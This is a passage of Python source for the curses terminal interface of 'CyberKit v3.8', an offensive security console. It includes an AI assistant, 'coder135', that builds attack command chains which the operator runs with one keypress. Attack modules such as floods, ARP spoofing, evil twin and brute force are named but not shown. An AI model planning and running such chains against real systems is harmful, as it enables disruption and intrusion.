                lines.append("^Y runs the whole chain in order")
                self.ai_log.append({"role": "sys", "text": "\n".join(lines)})
                continue
            if tag == "aidone":
                self.ai_busy = False
                continue
            if tag == "done":
                key, dur, rc = payload
                self.ran[key] = rc
                self.last = (key, dur, rc)
                if rc:
                    self.errs += 1
                self.status = "ARMED"
                self.ai_log.append({"role": "sys",
                                    "text": "[%s] rc=%d in %.2fs" % (key, rc, dur)})
                continue
            for line in (str(payload).splitlines() or [""]):
                self.out.append(line)
                self.tags.append(tag)
                self.tss.append(time.strftime("%H:%M:%S"))
                if tag == "err":
                    self.errs += 1
            if len(self.out) > 4000:
                self.out = self.out[-3000:]
                self.tags = self.tags[-3000:]
                self.tss = self.tss[-3000:]
            self.scroll = 0

    def _log_session(self, key, cfg, dur, rc):
        try:
            d = os.path.expanduser("~/cyberkit")
            os.makedirs(d, exist_ok=True)
            rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "module": key,
                   "cfg": cfg, "rc": rc, "seconds": round(dur, 3)}
            with open(os.path.join(d, "session.jsonl"), "a", encoding="utf-8") as f:
                f.write(json.dumps(rec) + "\n")
        except Exception:
            pass

    def run_tool(self):
        cfg = dict(self.buffers)
        if self.out:
            self.out.append("")
            self.tags.append("info")
            self.tss.append(time.strftime("%H:%M:%S"))
        self.ops += 1
        self.help_open = False
        shown = " ".join("%s=%s" % (k, v) for k, v in cfg.items() if str(v))
        self.emit(">>> %s  %s" % (self.tool["key"], shown), "info")
        self.status = "RUN %s" % self.tool["key"]
        threading.Thread(target=self._worker,
                         args=(self.tool["func"], cfg, self.tool["key"]),
                         daemon=True).start()

    def _worker(self, func, cfg, key):
        t0 = time.time()
        rc = 0
        self.emit("[%s] %s" % (key, HELP.get(key, "")[:110]), "meta")
        try:
            func(cfg, self.emit)
        except Exception as e:
            rc = 1
            self.emit("MODULE CRASH: %r" % e, "err")
        dur = time.time() - t0
        self.emit("[done] %s  %.2fs  rc=%d" % (key, dur, rc), "ok" if rc == 0 else "err")
        self._log_session(key, cfg, dur, rc)
        self.q.put(((key, dur, rc), "done"))

    def export_report(self):
        if not self.out:
            self.status = "NOTHING TO EXPORT"
            return
        ts = time.strftime("%Y%m%d_%H%M%S")
        path = os.path.expanduser("~/cyberkit/export_%s.json" % ts)
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            data = {"tool": self.tool["name"], "key": self.tool["key"],
                    "help": HELP.get(self.tool["key"], ""), "time": ts,
                    "config": dict(self.buffers), "lines": self.out,
                    "ai": self.ai_log}
            with open(path, "w") as f:
                json.dump(data, f, indent=2)
            self.status = "EXPORTED %s" % path
        except Exception as e:
            self.status = "EXPORT FAILED: %s" % e

    # --- live telemetry ---
    def _metrics(self):
        now = time.time()
        if self._m and now - self._m_at < 2.0:
            return self._m
        d = {}
        try:
            d["host"] = socket.gethostname() or "android"
        except Exception:
            d["host"] = "android"
        d["user"] = os.environ.get("USER") or os.environ.get("LOGNAME") or "operator"
        d["cpu"] = 0
        try:
            vals = [int(x) for x in open("/proc/stat").readline().split()[1:]]
            idle = vals[3] + (vals[4] if len(vals) > 4 else 0)
            total = sum(vals)
            if self._cpu_prev:
                dt = total - self._cpu_prev[0]
                di = idle - self._cpu_prev[1]
                if dt > 0:
                    d["cpu"] = max(0, min(100, int(100.0 * (dt - di) / dt)))
            self._cpu_prev = (total, idle)
        except Exception:
            pass
        try:
            mi = {}
            for ln in open("/proc/meminfo"):
                k, v = ln.split(":", 1)
                mi[k] = int(v.strip().split()[0])
            d["mem"] = (mi["MemTotal"] - mi["MemAvailable"]) / 1048576.0
            d["memtot"] = mi["MemTotal"] / 1048576.0
        except Exception:
            d["mem"] = d["memtot"] = 0.0
        try:
            d["procs"] = len([n for n in os.listdir("/proc") if n.isdigit()])
        except Exception:
            d["procs"] = 0
        d["bat"] = None
        try:
            for n in os.listdir("/sys/class/power_supply"):
                f = "/sys/class/power_supply/%s/capacity" % n
                if os.path.exists(f):
                    d["bat"] = open(f).read().strip()
                    break
        except Exception:
            pass
        if now - self._net_at > 6.0:
            pairs = []
            try:
                rc, out, _ = _run_sh("ip -o -4 addr show 2>/dev/null", timeout=3)
                for m in re.finditer(r"\d+:\s+(\S+)\s+inet\s+([\d.]+)", out or ""):
                    if m.group(1) != "lo":
                        pairs.append((m.group(1), m.group(2)))
            except Exception:
                pass
            self._net = pairs
            self._net_at = now
        d["net"] = list(self._net)
        d["root"] = _ROOT
        d["ai"] = _ai_ready()
        d["model"] = os.path.basename(_ai_model() or "none")
        self._m = d
        self._m_at = now
        return d

    def _fmt_dur(self, secs):
        secs = int(max(0, secs))
        return "%02d:%02d:%02d" % (secs // 3600, (secs % 3600) // 60, secs % 60)

    def _wrap(self, text, width):
        out = []
        for para in str(text).splitlines() or [""]:
            out.extend(textwrap.wrap(para, max(8, width)) or [""])
        return out

    # --- drawing primitives ---
    def _put(self, y, x, s, attr=0):
        try:
            h, w = self.scr.getmaxyx()
            if y < 0 or y >= h or x < 0 or x >= w:
                return
            limit = (w - x) if y < h - 1 else (w - x - 1)
            self.scr.addstr(y, x, s[:max(0, limit)], attr)
        except curses.error:
            pass

    def _rule(self, w, left="", right=""):
        left = (" %s " % left) if left else ""
        right = (" %s " % right) if right else ""
        mid = w - 2 - len(left) - len(right)
        if mid < 4:
            right = ""
            mid = w - 2 - len(left)
        if mid < 2:
            left = ""
            mid = w - 2
        return ("+" + left + "-" * max(0, mid) + right + "+")[:w]

    def box(self, y, x, hh, ww, title=""):
        if hh < 3 or ww < 4:
            return
        top = self._rule(ww, title)
        self._put(y, x, top, self.attr(1, curses.A_BOLD))
        for i in range(1, hh - 1):
            self._put(y + i, x, "|", self.attr(1))
            self._put(y + i, x + ww - 1, "|", self.attr(1))
        self._put(y + hh - 1, x, "+" + "-" * (ww - 2) + "+", self.attr(1))

    def bar(self, pct, blocks=18):
        filled = int(max(0, min(100, pct)) / 100 * blocks)
        return "[" + "#" * filled + "." * (blocks - filled) + "]"

    def draw_tabs(self, y, w):
        """Tab bar. When the tabs do not fit the width, the bar scrolls so the
        active tab is always visible and tappable."""
        self.tabs_hit = []
        labels = [" [%s]" % n if i == self.tab_idx else " %s" % n
                  for i, n in enumerate(TABS)]
        total = sum(len(x) for x in labels)
        if total <= w:
            start = 0
            labels = labels
        else:
            # scroll a window that always contains the active tab
            pad = 2
            start = 0
            used = 0
            for i in range(self.tab_idx, -1, -1):
                if used + len(labels[i]) > w - 8:
                    break
                used += len(labels[i])
                start = i
            end = start
            used = 0
            while end < len(labels):
                if used + len(labels[end]) > w - 4:
                    break
                used += len(labels[end])
                end += 1
            labels = labels[start:end]
        x = 0
        for off, text in enumerate(labels):
            i = start + off
            name = TABS[i]
            if i == self.tab_idx:
                self._put(y, x, text,
                          self.attr(CAT_PAIR.get(name, 6),
                                    curses.A_BOLD | curses.A_REVERSE))
            else:
                self._put(y, x, text, self.attr(CAT_PAIR.get(name, 6)))
            self.tabs_hit.append((x, x + len(text) - 1, i))
            x += len(text)
        if start > 0:
            self._put(y, 0, "<", self.attr(7, curses.A_BOLD))
        if start + len(labels) < len(TABS):
            self._put(y, max(0, x), ">", self.attr(7, curses.A_BOLD))

    def draw_tab_picker(self, h, w):
        """Big numbered tab grid - the phone-friendly way to pick a tab."""
        x, ww = 2, min(w - 4, 66)
        hh = min(h - 2, 4 + (len(TABS) + 1) // 2)
        y0 = max(1, (h - hh) // 2)
        self.box(y0, x, hh, ww, "PICK A TAB  //  tap the number")
        cells = []
        for i, name in enumerate(TABS):
            cells.append((i + 1, name))
        per = (len(cells) + 1) // 2
        for i, (num, name) in enumerate(cells):
            col = i // per
            row = i % per
            cx = x + 3 + col * 30
            cy = y0 + 2 + row
            if cy >= y0 + hh - 1:
                continue
            label = "%2d %s" % (num, name)
            active = (i == self.tab_idx)
            self._put(cy, cx, label[:14],
                      self.attr(12, curses.A_BOLD) if active else self.attr(6))
        self._put(y0 + hh - 1, x + 3, "press 1-%d, ESC to cancel" % len(TABS),
                  self.attr(1, curses.A_DIM))

    def draw(self):
        self.scr.erase()
        h, w = self.scr.getmaxyx()
        self.frame += 1
        if self.boot:
            self.draw_boot(h, w)
            return
        if h < 24 or w < 80:
            self._put(0, 0, "TERMINAL TOO SMALL - NEED 80x24", self.attr(4, curses.A_BOLD))
            self._put(1, 0, "resize or rotate the device", self.attr(7))
            self.scr.refresh()
            return
        self.draw_header(w)
        self.draw_tabs(7, w)
        body_y = 8
        body_h = h - 10
        if self.ai_open:
            self.draw_ai_overlay(body_y, 1, body_h, w - 2)
        else:
            self.draw_sidebar(body_y, 0, body_h, 30)
            mx = 31
            mw = w - 32
            nf = len(self.tool["fields"])
            card_h = max(8, min(12, 6 + nf))
            ai_h = max(7, min(11, body_h // 3))
            if body_h - card_h - ai_h < 4:
                ai_h = max(3, body_h - card_h - 4)
            if body_h - card_h - ai_h < 3:
                card_h = max(6, body_h - ai_h - 3)
            con_h = max(3, body_h - card_h - ai_h)
            self.draw_module(body_y, mx, card_h, mw)
            self.draw_console(body_y + card_h, mx, con_h, mw)
            self.draw_ai_panel(body_y + card_h + con_h, mx, ai_h, mw)
        self.draw_footer(h, w)
        if self.help_open:
            self.draw_dossier(h, w)
        if self.tab_picker:
            self.draw_tab_picker(h, w)
        self.scr.refresh()

    def draw_boot(self, h, w):
        title = "C Y B E R K I T   v 3 . 8"
        x = max(0, (w - len(title)) // 2)
        self._put(max(1, h // 2 - 10), x, title, self.attr(12, curses.A_BOLD))
        sub = "offensive security console  //  operator shell  //  local-first"
        self._put(max(1, h // 2 - 10) + 1, max(0, (w - len(sub)) // 2), sub,
                  self.attr(1, curses.A_DIM))
        sy = max(0, h // 2 - 7)
        for i, line in enumerate(SKULL):
            self._put(sy + i, max(0, (w - len(line)) // 2), line, self.attr(4, curses.A_BOLD))
        ly = sy + len(SKULL) + 1
        shown = min(self.boot_i, len(BOOT_LINES))
        for i in range(shown):
            text, tag = BOOT_LINES[i]
            pair = {"ok": 3, "err": 4, "info": 5, "out": 6}.get(tag, 6)
            self._put(ly + i, max(2, (w - 64) // 2), ("[%-6s] " % tag) + text[:54],
                      self.attr(pair))
        pct = int(100 * min(shown, len(BOOT_LINES)) / max(1, len(BOOT_LINES)))
        self._put(ly + shown + 1, max(2, (w - 40) // 2),
                  "%s %3d%%  %s" % (self.bar(pct, 18), pct,
                                    "HANDLING MODULES" if pct < 100 else "READY"),
                  self.attr(11, curses.A_BOLD))
        self._put(h - 2, 2, "press any key to skip", self.attr(1, curses.A_DIM))
        self.scr.refresh()

    def _threat(self):
        lvl = 0
        if self.errs:
            lvl += 1
        lvl += min(4, self.ops // 4)
        atk = {"httpflood", "slowloris", "synflood", "tlsflood", "smash", "smuggle",
               "cachepoison", "wafevade", "bruteforce", "eviltwin", "wifiatk",
               "arpmitm", "dnsspoof", "sqlixt", "btspam", "softap"}
        if any(self.ran.get(k) for k in atk):
            lvl += 3
        lvl = max(0, min(9, lvl))
        label = ["DORMANT", "LOW", "GUARDED", "ELEVATED", "ACTIVE", "AGGRESSIVE",
                 "HOSTILE", "CRITICAL", "SEVERE", "BLACK"][lvl]
        pair = 3 if lvl < 3 else (7 if lvl < 6 else 4)
        return label, lvl, pair

    def _cmd_preview(self):
        parts = ["python3", "cyberkit.py", self.tool["key"]]
        for f in self.tool["fields"]:
            k, _label, default = f
            v = str(self.buffers.get(k, "") or "")
            if not v or v == str(default):
                continue
            parts.append("%s=%s" % (k, v))
        return " ".join(parts)

    def draw_header(self, w):
        m = self._metrics()
        clock = time.strftime("%H:%M:%S")
        right = "%s@%s  %s" % (m["user"], m["host"], clock)
        self._put(0, 0, self._rule(w, "CYBERKIT v3.8 // OPERATOR CONSOLE", right),
                  self.attr(1, curses.A_BOLD))
        net = "  ".join("%s %s" % (i, ip) for i, ip in m["net"]) or "no uplink"
        root = {True: "ROOT", False: "user", None: "?"}.get(m["root"], "?")
        try:
            bat = int(m["bat"]) if m["bat"] else None
        except Exception:
            bat = None
        bat_s = ("%3d%%" % bat) if bat is not None else " -- "
        ai_s = "armed" if m["ai"] else "offline"
        tlabel, tlevel, tpair = self._threat()
        rows = [
            ("BAT %s  CPU %3d%% %s  MEM %.2f/%.2fG  PROC %d  UP %s" %
             (bat_s, m["cpu"], self.bar(m["cpu"], 8), m["mem"], m["memtot"],
              m["procs"], self._fmt_dur(time.time() - self.t0)),
             3 if (bat is None or bat > 20) else 4),
            ("NET %s   PRIV %s   AI %s %s" % (net, root, m["model"], ai_s),
             5 if m["net"] else 7),
            ("THREAT %-10s %s  OPS %-3d ERR %-3d MODULES %d" %
             (tlabel, self.bar(tlevel * 10, 10), self.ops, self.errs, len(TOOLS)),
             tpair),
        ]
        if self.last:
            k, dur, rc = self.last
            rows.append(("LAST %-12s rc=%d  %.2fs  LOG ~/cyberkit/session.jsonl" %
                         (k, rc, dur), 3 if rc == 0 else 4))
        else:
            rows.append(("LAST none   LOG ~/cyberkit/session.jsonl   "
                         "^A coder135   F1 dossier", 1))
        for i, (text, pair) in enumerate(rows):
            self._put(1 + i, 0, "|", self.attr(1))
            self._put(1 + i, 2, SKULL[i][:22], self.attr(4, curses.A_BOLD))
            self._put(1 + i, 26, text[:max(0, w - 28)], self.attr(pair))
            self._put(1 + i, w - 1, "|", self.attr(1))
        for r in range(1 + len(rows), 6):
            self._put(r, 0, "|", self.attr(1))
            self._put(r, 26, " " * max(0, w - 28), self.attr(7))
            self._put(r, w - 1, "|", self.attr(1))
        self._put(6, 0, "+" + "-" * (w - 2) + "+", self.attr(1))

    def draw_sidebar(self, y, x, hh, ww):
        label = "MODULES %d [%s]" % (len(self._visible()), self.cat_filter or "ALL")
        self.box(y, x, hh, ww, label)
        vis = self._visible()
        rows = hh - 2
        if not vis:
            self._put(y + 1, x + 2, "no module matches", self.attr(4))
            self._put(y + 2, x + 2, "^B/^N switch tab", self.attr(7))
            return
        if self.sel not in vis:
            self.sel = vis[0]
            self.tool = TOOLS[self.sel]
            self._reset_fields()
        pos = vis.index(self.sel)
        if pos < self.side_off:
            self.side_off = pos
        if pos >= self.side_off + rows:
            self.side_off = pos - rows + 1
        self.side_hit = []
        for i in range(rows):
            pi = self.side_off + i
            if pi >= len(vis):
                break
            ti = vis[pi]
            t = TOOLS[ti]
            self.side_hit.append((y + 1 + i, ti))
            active = ti == self.sel
            rc = self.ran.get(t["key"])
            mark = "+" if rc == 0 else ("!" if rc else " ")
            line = "%s %-16s %s %s" % (">" if active else " ", t["name"][:16], mark,
                                      t["cat"])
            if active:
                self._put(y + 1 + i, x + 1, line[:ww - 2].ljust(ww - 2),
                          self.attr(2, curses.A_BOLD))
            else:
                self._put(y + 1 + i, x + 1, line[:ww - 2].ljust(ww - 2),
                          self.attr(CAT_PAIR.get(t["cat"], 1)))

    def draw_module(self, y, x, hh, ww):
        t = self.tool
        nf = len(t["fields"])
        ftitle = "%s // %s" % (t["key"].upper(), t["cat"])
        if nf:
            ftitle += " // FIELD %d/%d" % (self.field_idx + 1, nf)
        self.box(y, x, hh, ww, ftitle)
        pair = CAT_PAIR.get(t["cat"], 1)
        row = y + 1
        self._put(row, x + 2, ("%s  %s" % (t["name"], t["desc"]))[:ww - 4],
                  self.attr(pair, curses.A_BOLD))
        row += 1
        hl = self._wrap(HELP.get(t["key"], ""), max(20, ww - 4))
        for line in hl[:1]:
            if row >= y + hh - 2:
                break
            self._put(row, x + 2, line[:ww - 4], self.attr(1, curses.A_DIM))
            row += 1
        row += 1
        fields = t["fields"]
        if not fields:
            self._put(row, x + 2, "no inputs - ENTER runs with defaults", self.attr(7))
            return
        avail = max(0, y + hh - 1 - row - 1)
        if avail <= 0:
            self._put(y + hh - 2, x + 2, ("> " + self._cmd_preview())[:ww - 4],
                      self.attr(12, curses.A_BOLD))
            return
        if self.field_idx < self.field_off:
            self.field_off = self.field_idx
        if self.field_idx >= self.field_off + avail:
            self.field_off = self.field_idx - avail + 1
        self.field_off = max(0, min(self.field_off, max(0, nf - avail)))
        self.field_hit = []
        for idx in range(self.field_off, min(nf, self.field_off + avail)):
            key, label, default = fields[idx]
            active = idx == self.field_idx
            self.field_hit.append((row, idx))
            lab = ("[ %s ]" % label)[:29]
            self._put(row, x + 2, lab.ljust(29),
                      self.attr(2, curses.A_BOLD) if active else self.attr(7))
            val = self.buffers.get(key, "")
            mark = ">" if active else " "
            self._put(row, x + 31, (mark + " " + val + ("_" if active else ""))[:max(0, ww - 33)],
                      self.attr(6, curses.A_BOLD if active else 0))
            row += 1
        py = y + hh - 2
        self._put(py, x + 2, ("> " + self._cmd_preview())[:ww - 4],
                  self.attr(12, curses.A_BOLD))

    def draw_console(self, y, x, hh, ww):
        self.box(y, x, hh, ww, "OUTPUT // %s" % self.tool["key"])
        rows = hh - 2
        if not self.out:
            hint = self.analyst or ("ready. ENTER runs the selected module; ^A asks coder135.")
            for i, line in enumerate(self._wrap(hint, max(20, ww - 4))[:rows]):
                self._put(y + 1 + i, x + 2, line[:ww - 4], self.attr(1, curses.A_DIM))
            return
        end = max(0, len(self.out) - self.scroll)
        start = max(0, end - rows)
        for i, li in enumerate(range(start, end)):
            pair = {"ok": 3, "err": 4, "info": 5, "out": 6, "meta": 7}.get(self.tags[li], 6)
            ts = self.tss[li] if li < len(self.tss) else ""
            self._put(y + 1 + i, x + 2, ts[:8], self.attr(1, curses.A_DIM))
            self._put(y + 1 + i, x + 11, self.out[li][:max(0, ww - 12)], self.attr(pair))

    def _ai_lines(self, width):
        out = []
        for m in self.ai_log:
            pref = {"user": "you> ", "ai": "ai  > ", "sys": "  # "}.get(m["role"], "     ")
            body = m.get("text", "")
            for i, line in enumerate(self._wrap(body or "thinking...", max(10, width - len(pref)))):
                out.append(((pref if i == 0 else " " * len(pref)) + line, m["role"]))
        return out

    def draw_ai_panel(self, y, x, hh, ww):
        state = "BUSY" if self.ai_busy else ("READY" if _ai_ready() else "OFFLINE")
        self.box(y, x, hh, ww, "coder135 // %s" % state)
        rows = hh - 2
        if rows < 1:
            return
        lines = self._ai_lines(ww - 4)
        tail = lines[-(rows - 1):] if rows > 1 else []
        for i, (txt, role) in enumerate(tail):
            pair = {"user": 5, "ai": 3, "sys": 7}.get(role, 6)
            self._put(y + 1 + i, x + 2, txt[:ww - 4], self.attr(pair))
        last = y + hh - 2
        if self.ai_chain and len(self.ai_chain) > 1:
            cmds = " | ".join(s.get("key", "?") for s in self.ai_chain)
            self._put(last, x + 2, ("^Y CHAIN> " + cmds)[:ww - 4],
                      self.attr(12, curses.A_BOLD))
        elif self.ai_suggest:
            self._put(last, x + 2, ("^R RUN> " + _ai_cmd_text(self.ai_suggest))[:ww - 4],
                      self.attr(7, curses.A_BOLD))
        else:
            self._put(last, x + 2, ("# " + (self.analyst or "^A ask coder135"))[:ww - 4],
                      self.attr(1, curses.A_DIM))

    def draw_ai_overlay(self, y, x, hh, ww):
        title = "coder135 // OPERATOR ASSISTANT // %s" % ("GENERATING" if self.ai_busy else "READY")
        self.box(y, x, hh, ww, title)
        lines = self._ai_lines(ww - 4)
        avail = max(1, hh - 4)
        if self.ai_scroll:
            end = max(0, len(lines) - self.ai_scroll)
            start = max(0, end - avail)
        else:
            start = max(0, len(lines) - avail)
            end = len(lines)
        pad = max(0, avail - (end - start))
        for i, (txt, role) in enumerate(lines[start:end]):
            pair = {"user": 5, "ai": 3, "sys": 7}.get(role, 6)
            self._put(y + 1 + pad + i, x + 2, txt[:ww - 4], self.attr(pair))
        sy = y + hh - 3
        if self.ai_chain and len(self.ai_chain) > 1:
            cmds = " | ".join(s.get("key", "?") for s in self.ai_chain)
            self._put(sy, x + 2, ("CHAIN> " + cmds + "   [^Y]")[:ww - 4],
                      self.attr(12, curses.A_BOLD))
        elif self.ai_suggest:
            self._put(sy, x + 2, ("RUN> " + _ai_cmd_text(self.ai_suggest) + "   [^R]")[:ww - 4],
                      self.attr(12, curses.A_BOLD))
        else:
            self._put(sy, x + 2, "state a goal: it builds the exact command chain"[:ww - 4],
                      self.attr(1, curses.A_DIM))
        inp = "ASK> " + self.ai_input + ("_" if self.frame % 8 < 4 else " ")
        self._put(y + hh - 2, x + 2, inp[:ww - 4], self.attr(2, curses.A_BOLD))

    def draw_footer(self, h, w):
        if self.searching:
            self._put(h - 1, 0, (" FIND: %s_ " % self.query).ljust(w - 1),
                      self.attr(11, curses.A_BOLD))
            self._put(h - 2, 0, " type to filter, ENTER accept, ESC cancel ".ljust(w - 1),
                      self.attr(1, curses.A_DIM))
            return
        if self.ai_open:
            keys = (" type a message  ENTER send  ^R run one  ^Y run chain  ^L clear chat"
                    "  PgUp/Dn scroll  ESC back ")
        else:
            keys = (" F1 dossier  ^A coder135  ^F find  ^B/^N tab  ^P tabs  ENTER run"
                    "  TAB field  ^R rerun  ^E export  ^L clear  ^Q quit ")
        self._put(h - 2, 0, keys[:w - 1], self.attr(1, curses.A_DIM))
        busy = any(t.name != "MainThread" and t.is_alive() for t in threading.enumerate())
        spin = "|/-\\"[self.frame % 4]
        led = ("%s %s " % (spin, self.status)) if busy else ("# %s " % self.status)
        if self.ai_busy:
            led = "%s AI GENERATING " % spin
        if busy or self.ai_busy:
            self._put(h - 1, 0, led.ljust(w - 1), self.attr(12, curses.A_BOLD))
        else:
            self._put(h - 1, 0, led.ljust(w - 1), self.attr(2, curses.A_BOLD))

    def draw_dossier(self, h, w):
        for yy in range(h):
            self._put(yy, 0, " " * w, 0)
        x, ww = 2, w - 4
        self.box(1, x, h - 3, ww, "MODULE DOSSIER")
        t = self.tool
        y = 2
        pair = CAT_PAIR.get(t["cat"], 1)
        self._put(y, x + 2, ("%s  //  %s  //  %s" % (t["name"].upper(), t["cat"], t["key"]))[:ww - 4],
                  self.attr(pair, curses.A_BOLD))
        y += 2
        self._put(y, x + 2, "WHAT IT DOES", self.attr(1, curses.A_BOLD))
        y += 1
        htxt = HELP.get(t["key"], "no description")
        for line in textwrap.wrap(htxt, max(20, ww - 6)):
            self._put(y, x + 3, line[:ww - 6], self.attr(6))
            y += 1
            if y >= h - 12:
                break
        y += 1
        self._put(y, x + 2, "INPUTS", self.attr(1, curses.A_BOLD))
        y += 1
        if t["fields"]:
            for key, label, default in t["fields"]:
                self._put(y, x + 3, ("%-12s %-34s default: %s" % (key, label, default))[:ww - 6],
                          self.attr(7))
                y += 1
                if y >= h - 8:
                    break
        else:
            self._put(y, x + 3, "(none - just press ENTER)", self.attr(7))
            y += 1
        y += 1
        ex = "python3 cyberkit.py %s" % t["key"]
        for key, label, default in t["fields"][:3]:
            if default and " " not in str(default):
                ex += " %s=%s" % (key, default)
        self._put(y, x + 2, "CLI", self.attr(1, curses.A_BOLD))
        y += 1
        self._put(y, x + 3, ex[:ww - 6], self.attr(5))
        y += 2
        self._put(min(h - 3, y), x + 2, "coder135  " + self.analyst[:ww - 14],
                  self.attr(1, curses.A_DIM))
        self._put(min(h - 3, y + 1), x + 2, "press any key to close", self.attr(1, curses.A_DIM))

    # --- ai console ---
    def _ai_submit(self, text):
        text = (text or "").strip()
        if self.ai_busy:
            self.ai_input = text
            self.status = "AI BUSY"
            return
        if not text:
            text = "explain %s" % self.tool["key"]
        self.ai_log.append({"role": "user", "text": text})
        self.ai_log.append({"role": "ai", "text": ""})
        self.ai_stream_idx = len(self.ai_log) - 1
        self.ai_busy = True
        self.ai_scroll = 0
        threading.Thread(target=self._ai_thread, args=(text,), daemon=True).start()

    def _ai_thread(self, text):
        try:
            plan = _ai_plan(text) if _ai_imperative(text) else None
            if plan:
                self.q.put((plan, "aisug"))
            chain = _ai_op(text) if _ai_imperative(text) else []
            if chain:
                self.q.put((chain, "aichain"))
            keys = _ai_rank(text, 1, 4)
            if not keys and _omni_has_context():
                full = _omni_stream(text, lambda t: self.q.put((t, "aitok")),
                                    max_tokens=200)
            else:
                focus = keys[0] if keys else self.tool["key"]
                ft = TOOL_BY_KEY.get(focus, self.tool)
                body = HELP.get(ft["key"], "")
                if len(body) > 300:
                    body = body[:300].rsplit(" ", 1)[0] + "..."
                note = "%s [%s] %s. %s" % (ft["key"], ft["cat"], ft["name"], body)
                self.q.put((note, "ainote"))
                prompt = ("NOTE: %s\n\nQuestion: %s\n\nRewrite the note in one sentence. "
                          "No new facts." % (note, text))
                full = _ai_stream(prompt, lambda t: self.q.put((t, "aitok")),
                                  system=_AI_SYS_CHAT, max_tokens=70, temp=0.1)
            if not (full or "").strip():
                err = _AI_STATE.get("last_error") or "model offline or empty answer"
                self.q.put(("[" + str(err)[:110] + "] run: ai action=status", "aitok"))
        except Exception as e:
            self.q.put(("[ai error: %r]" % e, "aitok"))
        finally:
            self.q.put((None, "aidone"))

    def _run_suggestion(self):
        plan = self.ai_suggest
        if not plan:
            self.status = "NO AI SUGGESTION"
            return
        tool = TOOL_BY_KEY.get(plan["key"])
        if not tool:
            return
        self.cat_filter = None
        self.tab_idx = 0
        self.mouse_ok = False
        self.tab_picker = False
        self.tabs_hit = []      # (x0, x1, index) for the tab bar
        self.side_hit = []      # (y0, y1, tool index) for the sidebar
        self.field_hit = []     # (y, field index) for the input rows
        self.query = ""
        self.sel = TOOLS.index(tool)
        self.tool = tool
        self.buffers = dict(plan["cfg"])
        self.field_idx = 0
        self.analyst = _ai_brief(tool["key"])
        self.ai_open = False
        self.ai_log.append({"role": "sys", "text": "executing %s" % plan["key"]})
        self.run_tool()

    def _run_chain(self):
        chain = self.ai_chain or []
        if not chain:
            self.status = "NO AI CHAIN"
            return
        self.ai_open = False
        self.status = "CHAIN %d STEPS" % len(chain)
        self.ai_log.append({"role": "sys",
                            "text": "executing chain: " +
                            " -> ".join(s.get("key", "?") for s in chain)})

        def runner():
            for i, s in enumerate(chain, 1):
                tool = TOOL_BY_KEY.get(s.get("key"))
                if not tool:
                    continue
                self.q.put(("=== chain %d/%d : %s ===" % (i, len(chain), s["key"]),
                            "sys"))

                def e(text, tag="out", _s=s):
                    self.q.put((text, tag))
                try:
                    tool["func"](s.get("cfg", {}), e)
                except Exception as ex:
                    self.q.put(("step %s failed: %r" % (s.get("key"), ex), "err"))
        threading.Thread(target=runner, daemon=True).start()

    def _handle_ai(self, ch):
        if ch == 27:
            self.ai_open = False
            return
        if ch in (10, 13):
            text = self.ai_input
            self.ai_input = ""
            self._ai_submit(text)
            return
        if ch in (127, 8):
            self.ai_input = self.ai_input[:-1]
            return
        if ch == 21:
            self.ai_input = ""
            return
        if ch == 18:
            self._run_suggestion()
            return
        if ch == 25:
            self._run_chain()
            return
        if ch == 12:
            self.ai_log = [{"role": "sys", "text": "chat cleared"}]
            self.ai_suggest = None
            self.ai_chain = []
            return
        if ch == curses.KEY_PPAGE:
            self.ai_scroll = min(len(self._ai_lines(60)), self.ai_scroll + 8)
            return
        if ch == curses.KEY_NPAGE:
            self.ai_scroll = max(0, self.ai_scroll - 8)
            return
        if 32 <= ch <= 126 and len(self.ai_input) < 240:
            self.ai_input += chr(ch)

    # --- touch / mouse ---
    def _tap(self, y, x):
        """Route a tap to whatever is under it."""
        # tab bar
        for x0, x1, idx in self.tabs_hit:
            if x0 <= x <= x1:
                if idx != self.tab_idx:
                    self._set_tab(idx)
                else:
                    self.status = "TAB %s" % TABS[idx]
                return True
        # module list
        for row, ti in self.side_hit:
            if row == y:
                self._pick(ti)
                self.status = "SELECTED %s" % TOOLS[ti]["key"]
                return True
        # input rows
        for row, idx in self.field_hit:
            if row == y:
                self.field_idx = idx
                self.status = "FIELD %s" % self.tool["fields"][idx][0]
                return True
        return False

    def _handle_mouse(self):
        try:
            _id, mx, my, _z, bstate = curses.getmouse()
        except Exception:
            return False
        if not (bstate & curses.BUTTON1_PRESSED):
            return False
        return self._tap(my, mx)

    # --- input ---
    def handle(self, ch):
        if os.environ.get("CYBERKIT_DEBUG_KEYS"):
            try:
                with open(os.path.expanduser("~/cyberkit/keys.log"), "a") as f:
                    f.write("%s ai_open=%s boot=%s\n" % (repr(ch), self.ai_open,
                                                          self.boot))
            except Exception:
                pass
        if self.boot:
            if ch != -1:
                self.boot = False
            return
        if self.help_open:
            if ch != -1:
                self.help_open = False
            return
        if self.searching:
            if ch in (10, 13, 27):
                self.searching = False
                if ch == 27:
                    self.query = ""
            elif ch in (127, 8):
                self.query = self.query[:-1]
            elif 32 <= ch <= 126:
                self.query += chr(ch)
            vis = self._visible()
            if vis and self.sel not in vis:
                self.sel = vis[0]
                self.tool = TOOLS[self.sel]
                self._reset_fields()
            return
        if ch == -1:
            return
        if ch == curses.KEY_MOUSE:
            self._handle_mouse()
            return
        if self.tab_picker:
            if ch == 27:
                self.tab_picker = False
                return
            if 49 <= ch <= 57:
                n = ch - 48
                if 1 <= n <= len(TABS):
                    self.tab_picker = False
                    self._set_tab(n - 1)
                return
            if ch in (curses.KEY_ENTER, 10, 13):
                self.tab_picker = False
                return
            return
        if ch in (17, 3):
            self.running = False
            return
        if ch in (1, curses.KEY_F4):
            self.ai_open = not self.ai_open
            self.ai_scroll = 0
            return
        if self.ai_open:
            self._handle_ai(ch)
            return
        if ch == 5:
            self.export_report()
            return
        if ch == 12:
            self.out, self.tags, self.tss, self.scroll = [], [], [], 0
            self.status = "CONSOLE CLEARED"
            return
        if ch == 18:
            self.run_tool()
            return
        if ch in (curses.KEY_F1, 7):
            self.help_open = True
            return
        if ch in (curses.KEY_F2, 6):
            self.searching = True
            return
        if ch in (curses.KEY_F3, 20):
            self._set_tab(self.tab_idx + 1)
            return
        if ch == 16:            # ^P - phone friendly tab picker
            self.tab_picker = not self.tab_picker
            return
        if ch == 2:             # ^B - previous tab
            self._set_tab(self.tab_idx - 1)
            return
        if ch == 14:            # ^N - next tab
            self._set_tab(self.tab_idx + 1)
            return
        if ch == 9:
            self._field(1)
            return
        if ch in (10, 13):
            self.run_tool()
            return
